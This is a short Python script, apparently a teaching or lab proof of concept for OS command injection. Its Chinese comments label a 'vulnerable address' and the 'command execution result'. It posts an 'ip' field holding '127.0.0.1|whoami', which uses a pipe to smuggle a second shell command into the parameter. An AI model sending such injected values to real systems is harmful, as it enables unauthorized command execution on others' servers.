import requests

#漏洞地址：
url = "http://www.baidu.com"

#请求体：
data = {
    "ip":"127.0.0.1|whoami"
}

#发送请求
fangwen = requests.post(url=url,data=data,timeout=3)

print("----命令执行结果----------")
print(fangwen.text)